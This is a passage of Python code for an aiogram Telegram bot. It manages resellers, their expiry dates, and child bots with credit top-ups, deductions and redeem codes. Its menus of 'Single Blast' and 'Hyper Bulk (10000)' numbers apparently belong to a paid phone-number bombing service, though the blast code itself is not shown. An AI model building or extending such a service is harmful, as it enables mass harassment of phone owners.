        f"👤 <b>Owner:</b> @{resell_username} (<code>{resell_chat_id}</code>)\n"
        f"{expiry_line}"
        f"<code>{'━'*28}</code>\n"
        f"🚀 <i>Bot is now running!</i>\n\n"
        f"⚠️ <b>Reseller sirf credits de sakta hai, resell nahi kar sakta!</b>",
        reply_markup=kb([("🔙 Resell Menu", "owner:resell:menu")]),
        parse_mode="HTML"
    )
    # Notify reseller
    try:
        await msg.bot.send_message(
            resell_chat_id,
            f"🎉 <b>Aapko Reseller Bana Diya Gaya!</b>\n"
            f"<code>{'━'*28}</code>\n"
            f"🏷 <b>Brand:</b> {brand}\n"
            f"🤖 <b>Aapka Bot:</b> @{bot_username}\n\n"
            f"<i>Aap is bot se credits de sakte hain aur redeem codes bana sakte hain.</i>\n"
            f"<b>Further reselling allowed nahi hai.</b>",
            parse_mode="HTML"
        )
    except:
        pass

@R.callback_query(F.data == "owner:resell:remove")
async def owner_resell_remove(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    resellers = d.get("resellers", {})
    if not resellers:
        await cq.answer("❌ Koi reseller nahi hai!", show_alert=True)
        return
    rows = []
    for uid_str, rdata in resellers.items():
        rows.append([btn(f"🗑 {rdata.get('brand_name','?')[:20]} (@{rdata.get('owner_username','?')[:15]})",
                        f"owner:resell:del:{uid_str}", EMOJI_CROSS, "🗑")])
    rows.append([btn("ʙᴀᴄᴋ", "owner:resell:menu", EMOJI_GEAR, "🔙")])
    await cq.message.edit_text(
        f"🗑 <b>Reseller Remove</b>\n\nKaunsa reseller hatana hai?",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=rows),
        parse_mode="HTML"
    )

@R.callback_query(F.data.startswith("owner:resell:del:"))
async def owner_resell_del(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    uid_str = cq.data.split("owner:resell:del:", 1)[1]
    rdata = d.get("resellers", {}).pop(uid_str, None)
    # Kill running task if any
    task = RESELLER_BOTS.pop(uid_str, None)
    if task and not task.done():
        task.cancel()
    save(d)
    brand = rdata.get("brand_name", "?") if rdata else "?"
    await cq.answer(f"✅ Reseller '{brand}' removed!")
    await owner_resell_menu(cq, state)

# ===========================================================================
# ⏳ RESELLER EXPIRY EXTEND — show list of resellers to extend
# ===========================================================================
@R.callback_query(F.data == "owner:resell:extend_menu")
async def owner_resell_extend_menu(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    resellers = d.get("resellers", {})
    if not resellers:
        await cq.answer("❌ Koi reseller nahi hai!", show_alert=True)
        return
    import datetime as _dt4, time as _t4
    rows = []
    for uid_str, rdata in resellers.items():
        exp_at = rdata.get("expires_at", 0)
        if exp_at > 0:
            remaining = max(0, int((exp_at - _t4.time()) / 86400))
            suffix = f"({remaining}d left)" if _t4.time() < exp_at else "(EXPIRED)"
        else:
            suffix = "(Lifetime)"
        label = f"⏳ {rdata.get('brand_name','?')[:18]} {suffix}"
        rows.append([InlineKeyboardButton(text=label, callback_data=f"owner:resell:ext:{uid_str}")])
    rows.append([InlineKeyboardButton(text="🔙 Back", callback_data="owner:resell:menu")])
    await cq.message.edit_text(
        "<b>⏳ Reseller Expiry Extend</b>\n<i>Select reseller to extend:</i>",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=rows),
        parse_mode="HTML"
    )

@R.callback_query(F.data.startswith("owner:resell:ext:"))
async def owner_resell_extend_pick(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    uid_str = cq.data.split("owner:resell:ext:", 1)[1]
    rdata = d.get("resellers", {}).get(uid_str)
    if not rdata:
        await cq.answer("❌ Reseller nahi mila!", show_alert=True)
        return
    await state.update_data(resell_extend_uid=uid_str)
    import datetime as _dt5, time as _t5
    exp_at = rdata.get("expires_at", 0)
    if exp_at > 0:
        cur_exp = _dt5.datetime.fromtimestamp(exp_at).strftime("%d %b %Y")
        exp_line = f"Current expiry: <code>{cur_exp}</code>"
    else:
        exp_line = "Current plan: <b>Lifetime</b>"
    await cq.message.edit_text(
        f"⏳ <b>Extend: {rdata.get('brand_name','?')}</b>\n"
        f"{exp_line}\n\n"
        f"<b>Kitne aur din extend karna hai?</b>\n"
        f"<i>Sirf number daalo, e.g. <code>30</code> (30 more days)</i>\n"
        f"<code>0</code> daalo = Lifetime ban jayega",
        reply_markup=kb([("❌ Cancel", "owner:resell:menu")]),
        parse_mode="HTML"
    )
    await state.set_state(S.resell_expiry)
    await state.update_data(resell_extend_mode=True)

@R.message(S.resell_expiry)
async def resell_got_expiry(msg: Message, state: FSMContext):
    if not is_owner(msg.from_user.id, load()):
        await state.clear()
        return
    fsmd = await state.get_data()
    is_extend = fsmd.get("resell_extend_mode", False)
    try:
        days = int(msg.text.strip())
        if days < 0:
            raise ValueError("negative")
    except (ValueError, TypeError):
        await msg.answer(
            "❌ <b>Valid number daalo!</b>\n"
            "e.g. <code>30</code> for 30 days, <code>0</code> for lifetime",
            parse_mode="HTML"
        )
        return

    import datetime as _dt6, time as _t6
    if is_extend:
        # EXTEND MODE
        uid_str = fsmd.get("resell_extend_uid")
        await state.clear()
        d = load()
        rdata = d.get("resellers", {}).get(uid_str)
        if not rdata:
            await msg.answer("❌ Reseller nahi mila!", parse_mode="HTML")
            return
        cur_exp = rdata.get("expires_at", 0)
        if days == 0:
            new_exp = 0  # lifetime
        elif cur_exp > 0 and _t6.time() < cur_exp:
            new_exp = cur_exp + days * 86400  # extend from current
        else:
            new_exp = int(_t6.time()) + days * 86400  # extend from now
        d["resellers"][uid_str]["expires_at"] = new_exp
        d["resellers"][uid_str]["plan_days"] = days
        save(d)
        if new_exp > 0:
            new_str = _dt6.datetime.fromtimestamp(new_exp).strftime("%d %b %Y")
            result = f"<b>New Expiry: <code>{new_str}</code></b>"
        else:
            result = "<b>Plan: ♾ Lifetime</b>"
        await msg.answer(
            f"✅ <b>Expiry Extended!</b>\n"
            f"<code>{'━'*28}</code>\n"
            f"🏷 Brand: <b>{rdata.get('brand_name','?')}</b>\n"
            f"{result}",
            reply_markup=kb([("🔙 Resell Menu", "owner:resell:menu")]),
            parse_mode="HTML"
        )
        # Notify reseller
        try:
            if new_exp > 0:
                notif = f"🎉 <b>Aapka plan extend ho gaya!</b>\nNew expiry: <code>{_dt6.datetime.fromtimestamp(new_exp).strftime('%d %b %Y')}</code>"
            else:
                notif = "🎉 <b>Aapka plan Lifetime ho gaya!</b>"
            await msg.bot.send_message(int(uid_str), notif, parse_mode="HTML")
        except:
            pass
    else:
        # NEW RESELLER FLOW
        expires_at = int(_t6.time()) + days * 86400 if days > 0 else 0
        await state.update_data(resell_days=days, resell_expires_at=expires_at)
        await state.set_state(S.resell_bot_token)
        if days > 0:
            exp_str = _dt6.datetime.fromtimestamp(expires_at).strftime("%d %b %Y")
            expiry_txt = f"<b>{days} din</b> (expires: <code>{exp_str}</code>)"
        else:
            expiry_txt = "<b>♾ Lifetime (no expiry)</b>"
        await msg.answer(
            f"✅ <b>Expiry set: {expiry_txt}</b>\n\n"
            f"<b>Step 5/5 — Reseller Bot Token</b>\n\n"
            f"Reseller ke bot ka token bhejo (@BotFather se milta hai):\n"
            f"<i>Example: 1234567890:AABBCCddeeFF...</i>\n\n"
            f"⚠️ <i>Bot already stopped/idle hona chahiye.</i>",
            reply_markup=kb([("❌ Cancel", "owner:resell:menu")]),
            parse_mode="HTML"
        )

async def start_reseller_bot(token: str, brand: str, owner_chat_id: int, owner_username: str, uid_str: str):
    """Launch a child reseller bot with full Owner & User power (Add/Deduct Credit, Bulk 3000, Redeem, Transfer, Stop)."""
    global RESELLER_BOTS
    try:
        import secrets
        child_bot = Bot(token=token)
        child_dp = Dispatcher(storage=MemoryStorage())
        child_R = Router()

        class ChildFSM(StatesGroup):
            add_cred_uid = State()
            add_cred_amt = State()
            deduct_cred_uid = State()
            deduct_cred_amt = State()
            add_all_amt = State()
            deduct_all_amt = State()
            gen_redeem_amt = State()
            enter_redeem = State()
            transfer_uid = State()
            transfer_amt = State()
            broadcast_msg = State()
            blast_target = State()
            blast_msg = State()
            blast_dur = State()
            bulk_targets = State()
            bulk_msg = State()
            bulk_dur = State()

        def _is_expired():
            d_curr = load()
            exp_at = d_curr.get("resellers", {}).get(uid_str, {}).get("expires_at", 0)
            return (exp_at > 0 and time.time() > exp_at)

        def _expiry_badge(rdata: dict) -> str:
            exp_at = rdata.get("expires_at", 0)
            if exp_at <= 0:
                return "♾ <b>Lifetime</b>"
            rem = max(0, int((exp_at - time.time()) / 86400))
            return f"⏳ <b>{rem}d left</b>"

        def _child_owner_panel_kb() -> InlineKeyboardMarkup:
            return InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text="💣 Sɪɴɢʟᴇ Bʟᴀsᴛ", callback_data="rs:blast"),
                 InlineKeyboardButton(text="💥 Hʏᴘᴇʀ Bᴜʟᴋ (10000)", callback_data="rs:bulk_blast")],
                [InlineKeyboardButton(text="💰 Aᴅᴅ Cʀᴇᴅɪᴛs", callback_data="rs:add_credits"),
                 InlineKeyboardButton(text="💸 Dᴇᴅᴜᴄᴛ Cʀᴇᴅɪᴛs", callback_data="rs:deduct_credits")],
                [InlineKeyboardButton(text="💰 Aᴅᴅ Aʟʟ", callback_data="rs:add_all_credits"),
                 InlineKeyboardButton(text="💳 Dᴇᴅᴜᴄᴛ Aʟʟ", callback_data="rs:deduct_all_credits")],
                [InlineKeyboardButton(text="🎁 Gᴇɴ Rᴇᴅᴇᴇᴍ", callback_data="rs:gen_redeem"),
                 InlineKeyboardButton(text="🎟 Rᴇᴅᴇᴇᴍ Lɪsᴛ", callback_data="rs:redeem_list")],
                [InlineKeyboardButton(text="👥 Mʏ Usᴇʀs", callback_data="rs:users:0"),
                 InlineKeyboardButton(text="📢 Bʀᴏᴀᴅᴄᴀsᴛ", callback_data="rs:broadcast")],
                [InlineKeyboardButton(text="📊 Lɪᴠᴇ Sᴛᴀᴛs", callback_data="rs:stats"),
                 InlineKeyboardButton(text="🔄 Rᴇғʀᴇsʜ", callback_data="rs:home")]
            ])

        def _child_user_panel_kb() -> InlineKeyboardMarkup:
            return InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text="💣 Sɪɴɢʟᴇ Bʟᴀsᴛ", callback_data="rs:blast"),
                 InlineKeyboardButton(text="💥 Hʏᴘᴇʀ Bᴜʟᴋ (10000)", callback_data="rs:bulk_blast")],
                [InlineKeyboardButton(text="🎁 Rᴇᴅᴇᴇᴍ Cᴏᴅᴇ", callback_data="rs:redeem"),
                 InlineKeyboardButton(text="💸 Tʀᴀɴsғᴇʀ Cʀᴇᴅɪᴛs", callback_data="rs:transfer")],
                [InlineKeyboardButton(text="👤 Mʏ Aᴄᴄᴏᴜɴᴛ", callback_data="rs:profile"),
                 InlineKeyboardButton(text="🔄 Rᴇғʀᴇsʜ", callback_data="rs:home")]
            ])

        def _child_owner_text(d_curr: dict) -> str:
            rdata = d_curr.get("resellers", {}).get(uid_str, {})
            r_users = rdata.get("users", {})
            r_codes = rdata.get("redeem_codes", {})
            total_cr = sum(u.get("credits", 0) for u in r_users.values())
            unused_codes = sum(1 for c in r_codes.values() if not c.get("used"))
            online_devs = len(get_cached_devices())
            return (
                f"👑 <b>{brand} — OWNER COMMAND CENTER</b>\n"
                f"<code>{'━'*28}</code>\n"
                f"⚡ <b>Engine:</b> 🟢 HYPER 1500x ({MAX_BULK_NUMBERS:,} Bulk)\n"
                f"📡 <b>Devices:</b> <b>{online_devs:,}</b> Online\n"
                f"👥 <b>Total Users:</b> <b>{len(r_users):,}</b>\n"
                f"💰 <b>Total Credits:</b> <b>{total_cr:,}</b> CR\n"
                f"🎁 <b>Active Codes:</b> <b>{unused_codes}</b> unused\n"
                f"📅 <b>Plan:</b> {_expiry_badge(rdata)}\n"
                f"<code>{'━'*28}</code>\n"
                f"<i>Manage users, credits, codes &amp; blasts below 👇</i>"
            )

        def _child_user_text(u_id: int, first_name: str, d_curr: dict) -> str:
            r_users = d_curr.get("resellers", {}).get(uid_str, {}).get("users", {})
            u_info = r_users.get(str(u_id), {})
            user_cr = u_info.get("credits", 0)
            user_uses = u_info.get("uses", 0)
            online_devs = len(get_cached_devices())
            return (
                f"💣 <b>{brand}</b>\n"
                f"<code>{'━'*28}</code>\n"
                f"👤 <b>Welcome, {first_name}!</b>\n"
                f"🆔 <b>User ID:</b> <code>{u_id}</code>\n"
                f"💰 <b>Your Credits:</b> <b>{user_cr:,}</b>\n"
                f"🔢 <b>Blasts Used:</b> <b>{user_uses:,}</b>\n"
                f"📡 <b>Online APIs:</b> <b>{online_devs:,}</b> Devices\n"
                f"💥 <b>Bulk Limit:</b> <b>{MAX_BULK_NUMBERS:,}</b> Numbers\n"
                f"<code>{'━'*28}</code>\n"
                f"<i>Need credits? Contact @{owner_username}</i>"
            )

        @child_R.message(CommandStart())
        async def child_start(msg: Message, state: FSMContext):
            await state.clear()
            if _is_expired():
                await msg.answer(
                    f"⛔ <b>{brand} — Plan Expired!</b>\n"
                    f"<code>{'━'*28}</code>\n"
                    f"<i>Yeh bot ka subscription expire ho chuka hai. Kripya main owner se contact karke renew karwayein.</i>",
                    parse_mode="HTML"
                )
                return

            is_child_owner = (msg.from_user.id == owner_chat_id)
            d = load()
            reseller_data = d.setdefault("resellers", {}).setdefault(uid_str, {})
            reseller_users = reseller_data.setdefault("users", {})
            uid = msg.from_user.id
            user_key = str(uid)
            if user_key not in reseller_users:
                reseller_users[user_key] = {
                    "name": msg.from_user.full_name,
                    "username": msg.from_user.username or "",
                    "credits": 0,
                    "uses": 0,
                    "joined_at": int(time.time())
                }
                save(d)
            else:
                if msg.from_user.full_name:
                    reseller_users[user_key]["name"] = msg.from_user.full_name
                if msg.from_user.username:
                    reseller_users[user_key]["username"] = msg.from_user.username
                save(d)

            if is_child_owner:
                await msg.answer(_child_owner_text(d), reply_markup=_child_owner_panel_kb(), parse_mode="HTML")
            else:
                await msg.answer(_child_user_text(uid, msg.from_user.first_name, d), reply_markup=_child_user_panel_kb(), parse_mode="HTML")

        @child_R.callback_query(F.data == "rs:home")
        async def child_home(cq: CallbackQuery, state: FSMContext):
            await state.clear()
            if _is_expired():
                await cq.answer("⛔ Plan Expired!", show_alert=True)
                return
            is_child_owner = (cq.from_user.id == owner_chat_id)
            d = load()
            if is_child_owner:
                await cq.message.edit_text(_child_owner_text(d), reply_markup=_child_owner_panel_kb(), parse_mode="HTML")
            else:
                await cq.message.edit_text(_child_user_text(cq.from_user.id, cq.from_user.first_name, d), reply_markup=_child_user_panel_kb(), parse_mode="HTML")

        @child_R.callback_query(F.data == "noop")
        async def child_noop(cq: CallbackQuery):
            await cq.answer()

        @child_R.callback_query(F.data == "rs:profile")
        async def child_profile(cq: CallbackQuery):
            d = load()
            u_info = d.get("resellers", {}).get(uid_str, {}).get("users", {}).get(str(cq.from_user.id), {})
            user_cr = u_info.get("credits", 0)
            user_uses = u_info.get("uses", 0)
            await cq.message.edit_text(
                f"👤 <b>My Account — {brand}</b>\n"
                f"<code>{'━'*28}</code>\n"
                f"🆔 <b>User ID:</b> <code>{cq.from_user.id}</code>\n"
                f"💰 <b>Credits:</b> <b>{user_cr:,}</b>\n"
                f"🔢 <b>Blasts Used:</b> <b>{user_uses:,}</b>\n\n"
                f"<i>Need more credits? Contact bot owner: @{owner_username}</i>",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="🎁 Redeem Code", callback_data="rs:redeem"),
                     InlineKeyboardButton(text="💸 Transfer", callback_data="rs:transfer")],
                    [InlineKeyboardButton(text="🔙 Back", callback_data="rs:home")]
                ]),
                parse_mode="HTML"
            )

        # --- OWNER ACTIONS: ADD & DEDUCT CREDITS ---
        @child_R.callback_query(F.data == "rs:add_credits")
        async def child_add_credits_btn(cq: CallbackQuery, state: FSMContext):
            if cq.from_user.id != owner_chat_id:
                await cq.answer("🚫 Owner Only!", show_alert=True)
                return
            await state.set_state(ChildFSM.add_cred_uid)
            await cq.message.edit_text(
                f"💰 <b>Add Credits to User</b>\n"
                f"<code>{'━'*28}</code>\n\n"
                f"Jis user ko credits dene hain uska <b>Telegram Chat ID</b> bhejo:",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="👥 View User IDs", callback_data="rs:users:0")],
                    [InlineKeyboardButton(text="❌ Cancel", callback_data="rs:home")]
                ]),
                parse_mode="HTML"
            )

        @child_R.message(ChildFSM.add_cred_uid)
        async def child_got_add_uid(msg: Message, state: FSMContext):
            if msg.from_user.id != owner_chat_id:
                await state.clear()
                return
            try:
                target_uid = int(msg.text.strip())
            except ValueError:
                await msg.answer("❌ Valid numeric Telegram Chat ID bhejo!", parse_mode="HTML")
                return
            d = load()
            cur_bal = d.get("resellers", {}).get(uid_str, {}).get("users", {}).get(str(target_uid), {}).get("credits", 0)
            await state.update_data(target_uid=target_uid)
            await state.set_state(ChildFSM.add_cred_amt)
            await msg.answer(
                f"✅ <b>Target ID:</b> <code>{target_uid}</code>\n"
                f"💳 <b>Current Balance:</b> <b>{cur_bal:,}</b> CR\n\n"
                f"Kitne credits add karne hain? <i>(Number likho)</i>:",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="❌ Cancel", callback_data="rs:home")]
                ]),
                parse_mode="HTML"
            )

        @child_R.message(ChildFSM.add_cred_amt)
        async def child_got_add_amt(msg: Message, state: FSMContext):
            if msg.from_user.id != owner_chat_id:
                await state.clear()
                return
            try:
                amt = int(msg.text.strip())
                if amt <= 0:
                    raise ValueError
            except ValueError:
                await msg.answer("❌ Valid positive number bhejo!", parse_mode="HTML")
                return
            data = await state.get_data()
            target_uid = data.get("target_uid")
            await state.clear()
            d = load()
            r_users = d.setdefault("resellers", {}).setdefault(uid_str, {}).setdefault("users", {})
            u_entry = r_users.setdefault(str(target_uid), {"name": str(target_uid), "credits": 0, "uses": 0, "joined_at": int(time.time())})
            u_entry["credits"] = u_entry.get("credits", 0) + amt
            save(d)
            await msg.answer(
                f"✅ <b>Credits Added Successfully!</b>\n"
                f"<code>{'━'*28}</code>\n"
                f"👤 <b>User:</b> <code>{target_uid}</code>\n"
                f"💰 <b>Added:</b> <b>+{amt:,}</b> credits\n"
                f"💳 <b>New Balance:</b> <b>{u_entry['credits']:,}</b>",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="➕ Add More", callback_data="rs:add_credits"),
                     InlineKeyboardButton(text="🔙 Menu", callback_data="rs:home")]
                ]),
                parse_mode="HTML"
            )
            try:
                await child_bot.send_message(
                    target_uid,
                    f"🎉 <b>Credits Received!</b>\n"
                    f"Aapko <b>+{amt:,}</b> credits diye gaye hain!\n"
                    f"💳 Total Credits: <b>{u_entry['credits']:,}</b>",
                    parse_mode="HTML"
                )
            except Exception:
                pass

        @child_R.callback_query(F.data == "rs:deduct_credits")
        async def child_deduct_credits_btn(cq: CallbackQuery, state: FSMContext):
            if cq.from_user.id != owner_chat_id:
                await cq.answer("🚫 Owner Only!", show_alert=True)
                return
            await state.set_state(ChildFSM.deduct_cred_uid)
            await cq.message.edit_text(
                f"💸 <b>Deduct Credits from User</b>\n"
                f"<code>{'━'*28}</code>\n\n"
                f"Jis user ke credits cut karne hain uska <b>Telegram Chat ID</b> bhejo:",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="👥 View User IDs", callback_data="rs:users:0")],
                    [InlineKeyboardButton(text="❌ Cancel", callback_data="rs:home")]
                ]),
                parse_mode="HTML"
            )

        @child_R.message(ChildFSM.deduct_cred_uid)
        async def child_got_deduct_uid(msg: Message, state: FSMContext):
            if msg.from_user.id != owner_chat_id:
                await state.clear()
                return
            try:
                target_uid = int(msg.text.strip())
            except ValueError:
                await msg.answer("❌ Valid numeric Telegram Chat ID bhejo!", parse_mode="HTML")
                return
            d = load()
            r_users = d.get("resellers", {}).get(uid_str, {}).get("users", {})
            u_entry = r_users.get(str(target_uid))
            if not u_entry:
                await state.clear()
                await msg.answer(
                    f"❌ User <code>{target_uid}</code> is bot me registered nahi hai!",
                    reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                        [InlineKeyboardButton(text="🔁 Try Again", callback_data="rs:deduct_credits"),
                         InlineKeyboardButton(text="🔙 Menu", callback_data="rs:home")]
                    ]),
                    parse_mode="HTML"
                )
                return
            cur_bal = u_entry.get("credits", 0)
            if cur_bal <= 0:
                await state.clear()
                await msg.answer(
                    f"⚠️ User <code>{target_uid}</code> ke paas pehle se <b>0</b> credits hain.",
                    reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                        [InlineKeyboardButton(text="🔙 Menu", callback_data="rs:home")]
                    ]),
                    parse_mode="HTML"
                )
                return
            await state.update_data(target_uid=target_uid)
            await state.set_state(ChildFSM.deduct_cred_amt)
            await msg.answer(
                f"👤 <b>Target ID:</b> <code>{target_uid}</code> ({u_entry.get('name','User')})\n"
                f"💳 <b>Current Balance:</b> <b>{cur_bal:,}</b> CR\n\n"
                f"Kitne credits deduct karne hain? <i>(Number likho)</i>:",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text=f"💯 Deduct All ({cur_bal:,} → 0)", callback_data=f"rs:deduct_zero:{target_uid}")],
                    [InlineKeyboardButton(text="❌ Cancel", callback_data="rs:home")]
                ]),
                parse_mode="HTML"
            )

        @child_R.callback_query(F.data.startswith("rs:deduct_zero:"))
        async def child_deduct_zero_btn(cq: CallbackQuery, state: FSMContext):
            if cq.from_user.id != owner_chat_id:
                await cq.answer("🚫 Owner Only!", show_alert=True)
                return
            await state.clear()
            target_uid = cq.data.split("rs:deduct_zero:", 1)[1]
            d = load()
            r_users = d.get("resellers", {}).get(uid_str, {}).get("users", {})
            u_entry = r_users.get(target_uid)
            if not u_entry:
                await cq.answer("❌ User nahi mila!", show_alert=True)
                return
            cut_amt = u_entry.get("credits", 0)
            u_entry["credits"] = 0
            save(d)
            await cq.message.edit_text(
                f"✅ <b>All Credits Deducted!</b>\n"
                f"<code>{'━'*28}</code>\n"
                f"👤 <b>User:</b> <code>{target_uid}</code>\n"
                f"💸 <b>Deducted:</b> <b>-{cut_amt:,}</b> credits\n"
                f"💳 <b>New Balance:</b> <b>0</b>",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="🔙 Back to Menu", callback_data="rs:home")]
                ]),
                parse_mode="HTML"
            )
            try:
                await child_bot.send_message(
                    int(target_uid),
                    f"⚠️ <b>Credits Deducted!</b>\n-{cut_amt:,} credits cut ho gaye.\n💳 Balance: <b>0</b>",
                    parse_mode="HTML"
                )
            except Exception:
                pass

        @child_R.message(ChildFSM.deduct_cred_amt)
        async def child_got_deduct_amt(msg: Message, state: FSMContext):
            if msg.from_user.id != owner_chat_id:
                await state.clear()
                return
            try:
                amt = int(msg.text.strip())
                if amt <= 0:
                    raise ValueError
            except ValueError:
                await msg.answer("❌ Valid positive number bhejo!", parse_mode="HTML")
                return
            data = await state.get_data()
            target_uid = data.get("target_uid")
            d = load()
            r_users = d.get("resellers", {}).get(uid_str, {}).get("users", {})
            u_entry = r_users.get(str(target_uid))
            if not u_entry:
                await state.clear()
                await msg.answer("❌ User nahi mila!", parse_mode="HTML")
                return
            cur_bal = u_entry.get("credits", 0)
            if amt > cur_bal:
                await msg.answer(
                    f"❌ Insufficient balance! User ke paas sirf <b>{cur_bal:,}</b> credits hain.\n"
                    f"<i>Chhota number likho ya 'Deduct All' dabao.</i>",
                    reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                        [InlineKeyboardButton(text=f"💯 Deduct All ({cur_bal:,} → 0)", callback_data=f"rs:deduct_zero:{target_uid}")],
                        [InlineKeyboardButton(text="❌ Cancel", callback_data="rs:home")]
                    ]),
                    parse_mode="HTML"
                )
                return
            await state.clear()
            u_entry["credits"] = cur_bal - amt
            save(d)
            await msg.answer(
                f"✅ <b>Credits Deducted Successfully!</b>\n"
                f"<code>{'━'*28}</code>\n"
                f"👤 <b>User:</b> <code>{target_uid}</code>\n"
                f"💸 <b>Deducted:</b> <b>-{amt:,}</b> credits\n"
                f"💳 <b>New Balance:</b> <b>{u_entry['credits']:,}</b>",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="💸 Deduct More", callback_data="rs:deduct_credits"),
                     InlineKeyboardButton(text="🔙 Menu", callback_data="rs:home")]
                ]),
                parse_mode="HTML"
            )
            try:
                await child_bot.send_message(
                    target_uid,
                    f"⚠️ <b>Credits Deducted!</b>\n"
                    f"<b>-{amt:,}</b> credits deduct hue.\n"
                    f"💳 Remaining Credits: <b>{u_entry['credits']:,}</b>",
                    parse_mode="HTML"
                )
            except Exception:
                pass

        # --- OWNER ACTIONS: ADD ALL & DEDUCT ALL ---
        @child_R.callback_query(F.data == "rs:add_all_credits")
        async def child_add_all_btn(cq: CallbackQuery, state: FSMContext):
            if cq.from_user.id != owner_chat_id:
                await cq.answer("🚫 Owner Only!", show_alert=True)
                return
            await state.set_state(ChildFSM.add_all_amt)
            await cq.message.edit_text(
                f"💰 <b>Add Credits to ALL Users</b>\n"
                f"<code>{'━'*28}</code>\n\n"
                f"Har user ko kitne bonus credits dene hain? <i>(Number likho)</i>:",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="❌ Cancel", callback_data="rs:home")]
                ]),
                parse_mode="HTML"
            )

        @child_R.message(ChildFSM.add_all_amt)
        async def child_got_add_all_amt(msg: Message, state: FSMContext):
            if msg.from_user.id != owner_chat_id:
                await state.clear()
                return
            try:
                amt = int(msg.text.strip())
                if amt <= 0:
                    raise ValueError
            except ValueError:
                await msg.answer("❌ Valid positive number bhejo!", parse_mode="HTML")
                return
            await state.clear()
            d = load()
            r_users = d.get("resellers", {}).get(uid_str, {}).get("users", {})
            for u_entry in r_users.values():
                u_entry["credits"] = u_entry.get("credits", 0) + amt
            save(d)
            await msg.answer(
                f"✅ <b>Bonus Credits Added to All!</b>\n"
                f"👥 Users updated: <b>{len(r_users)}</b>\n"
                f"💰 Added each: <b>+{amt:,}</b> CR",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="🔙 Back to Menu", callback_data="rs:home")]
                ]),
                parse_mode="HTML"
            )

        @child_R.callback_query(F.data == "rs:deduct_all_credits")
        async def child_deduct_all_btn(cq: CallbackQuery, state: FSMContext):
            if cq.from_user.id != owner_chat_id:
                await cq.answer("🚫 Owner Only!", show_alert=True)
                return
            await state.set_state(ChildFSM.deduct_all_amt)
            await cq.message.edit_text(
                f"💳 <b>Deduct Credits from ALL Users</b>\n"
                f"<code>{'━'*28}</code>\n\n"
                f"Sabhi users se kitne credits cut karne hain? <i>(0 se neeche nahi jayega)</i>:",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="❌ Cancel", callback_data="rs:home")]
                ]),
                parse_mode="HTML"
            )

        @child_R.message(ChildFSM.deduct_all_amt)
        async def child_got_deduct_all_amt(msg: Message, state: FSMContext):
            if msg.from_user.id != owner_chat_id:
                await state.clear()
                return
            try:
                amt = int(msg.text.strip())
                if amt <= 0:
                    raise ValueError
            except ValueError:
                await msg.answer("❌ Valid positive number bhejo!", parse_mode="HTML")
                return
            await state.clear()
            d = load()
            r_users = d.get("resellers", {}).get(uid_str, {}).get("users", {})
            for u_entry in r_users.values():
                u_entry["credits"] = max(0, u_entry.get("credits", 0) - amt)
            save(d)
            await msg.answer(
                f"✅ <b>Credits Deducted from All!</b>\n"
                f"👥 Users updated: <b>{len(r_users)}</b>\n"
                f"💸 Deducted up to: <b>-{amt:,}</b> CR each",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="🔙 Back to Menu", callback_data="rs:home")]
                ]),
                parse_mode="HTML"
            )

        @child_R.callback_query(F.data == "rs:gen_redeem")
        async def child_gen_redeem_btn(cq: CallbackQuery, state: FSMContext):
            if cq.from_user.id != owner_chat_id:
                await cq.answer("🚫 Owner Only!", show_alert=True)
                return
            await state.set_state(ChildFSM.gen_redeem_amt)
            await cq.message.edit_text(
                f"🎁 <b>Generate Redeem Code</b>\n"
                f"<code>{'━'*28}</code>\n\n"
                f"Kitne credits ka redeem code banana hai? <i>(Number likho)</i>:",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="❌ Cancel", callback_data="rs:home")]
                ]),
                parse_mode="HTML"
            )

        @child_R.message(ChildFSM.gen_redeem_amt)
        async def child_got_redeem_amt(msg: Message, state: FSMContext):
            if msg.from_user.id != owner_chat_id:
                await state.clear()
                return
            try:
                amt = int(msg.text.strip())
                if amt <= 0:
                    raise ValueError
            except ValueError:
                await msg.answer("❌ Valid positive number bhejo!", parse_mode="HTML")
                return
            await state.clear()
            code_prefix = re.sub(r'[^A-Za-z0-9]', '', brand)[:4].upper() or "CODE"
            code = f"{code_prefix}-{secrets.token_hex(3).upper()}"
            d = load()
            r_codes = d.setdefault("resellers", {}).setdefault(uid_str, {}).setdefault("redeem_codes", {})
            r_codes[code] = {
                "amount": amt,
                "created_at": int(time.time()),
                "used": False,
                "used_by": None
            }
            save(d)
            await msg.answer(
                f"🎁 <b>Redeem Code Created!</b>\n"
                f"<code>{'━'*28}</code>\n"
                f"🎟 <b>Code:</b> <code>{code}</code>\n"
